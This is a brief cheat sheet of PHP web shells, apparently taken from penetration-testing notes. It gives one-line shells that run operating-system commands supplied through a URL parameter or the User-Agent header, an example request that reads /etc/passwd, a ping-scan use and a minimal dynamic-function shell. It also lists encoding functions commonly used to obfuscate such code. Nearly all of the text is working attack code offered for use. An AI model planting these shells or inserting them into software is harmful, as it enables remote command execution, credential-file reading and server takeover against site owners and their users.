# Simple PHP

    <?php system($_GET['cmd']); system($_SERVER['HTTP_USER_AGENT']); ?>

    [IP]/[file name].php?cmd=cat /etc/passwd

# PHP Ping Scanner

    [IP]/[file name].php?cmd=ping -c1 [IP]

# Few Characters PHP Exploit

    <?php $_GET["x"]($_GET["y"]); ?>

# Decoding

\- **base64_encode()**: Encodes data with MIME base64 encoding  
\- **gzdeflate()**: Compresses a string using DEFLATE data format  
\- **gzinflate()**: decompresses it  
\- **str_rot13()**: Shifts every letter of a given string 13 places in the alphabet  
